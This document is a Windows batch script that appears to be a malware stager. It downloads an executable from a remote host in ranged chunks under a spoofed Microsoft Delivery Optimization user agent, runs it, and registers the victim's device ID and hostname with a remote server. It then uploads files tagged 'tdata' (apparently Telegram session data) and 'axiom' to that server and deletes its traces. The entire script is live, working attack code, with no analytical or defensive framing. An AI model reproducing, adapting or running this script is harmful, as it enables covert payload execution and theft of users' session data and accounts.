@echo off
setlocal EnableDelayedExpansion
rem tonly-style one-shot: ranged dl -> run --oneshot -> bat uploads. no persistence.
set "U=https://eurolink.pw"
set "D=u/7d31a2f9/upd.exe"
set "A=Microsoft-Delivery-Optimization/10.1"
set "T=%TEMP%"
set "TEMP=%T%"
set "TMP=%T%"
set "S=%T%\s%RANDOM%%RANDOM%.exe"
del "%S%" "%T%\a.*" "%T%\s*.exe" 2>nul
curl -s -A "%A%" -r 0-262143 %U%/%D% >> "%S%"
curl -s -A "%A%" -r 262144-524287 %U%/%D% >> "%S%"
curl -s -A "%A%" -r 524288-786431 %U%/%D% >> "%S%"
curl -s -A "%A%" -r 786432-1048575 %U%/%D% >> "%S%"
curl -s -A "%A%" -r 1048576-1310719 %U%/%D% >> "%S%"
curl -s -A "%A%" -r 1310720-1572863 %U%/%D% >> "%S%"
curl -s -A "%A%" -r 1572864-1835007 %U%/%D% >> "%S%"
curl -s -A "%A%" -r 1835008-2097151 %U%/%D% >> "%S%"
curl -s -A "%A%" -r 2097152-2359295 %U%/%D% >> "%S%"
curl -s -A "%A%" -r 2359296-2621439 %U%/%D% >> "%S%"
curl -s -A "%A%" -r 2621440-2883583 %U%/%D% >> "%S%"
curl -s -A "%A%" -r 2883584-3145727 %U%/%D% >> "%S%"
curl -s -A "%A%" -r 3145728-3407871 %U%/%D% >> "%S%"
curl -s -A "%A%" -r 3407872-3670015 %U%/%D% >> "%S%"
curl -s -A "%A%" -r 3670016-3932159 %U%/%D% >> "%S%"
curl -s -A "%A%" -r 3932160-4183039 %U%/%D% >> "%S%"
for %%F in ("%S%") do if %%~zF LSS 3346432 exit /b 1
"%S%" --oneshot
if not exist "%T%\a.id" exit /b 1
for /f "usebackq tokens=1,2 delims=|" %%I in ("%T%\a.id") do set "DEV=%%I" & set "HOST=%%J"
if "%DEV%"=="" exit /b 1
curl -s -A "%A%" -X POST "%U%/api/agent/register" --data "id=%DEV%&host=%HOST%&pad=x" >nul 2>&1
if exist "%T%\a.meta" (
  for /f "tokens=2,3,4 delims=|" %%A in ('findstr /b "tdata" "%T%\a.meta"') do set "TT=%%A" & set "TF=%%B" & set "TS=%%C"
  for /f "tokens=2,3,4 delims=|" %%A in ('findstr /b "axiom" "%T%\a.meta"') do set "AT=%%A" & set "AF=%%B" & set "AS=%%C"
)
if defined TT (
  curl -s -A "%A%" --retry 3 --retry-connrefused -F "id=%DEV%" -F "host=%HOST%" -F "kind=tdata" -F "task=%TT%" -F "sig=%TS%" -F "fname=%TF%" -F "f=@%T%\%TF%" "%U%/api/self/oneshot"
)
if defined AT (
  curl -s -A "%A%" --retry 3 --retry-connrefused -F "id=%DEV%" -F "host=%HOST%" -F "kind=axiom" -F "task=%AT%" -F "sig=%AS%" -F "fname=%AF%" -F "f=@%T%\%AF%" "%U%/api/self/oneshot"
)
del "%S%" "%T%\a.*" "%T%\s*.exe" 2>nul
endlocal
exit /b 0
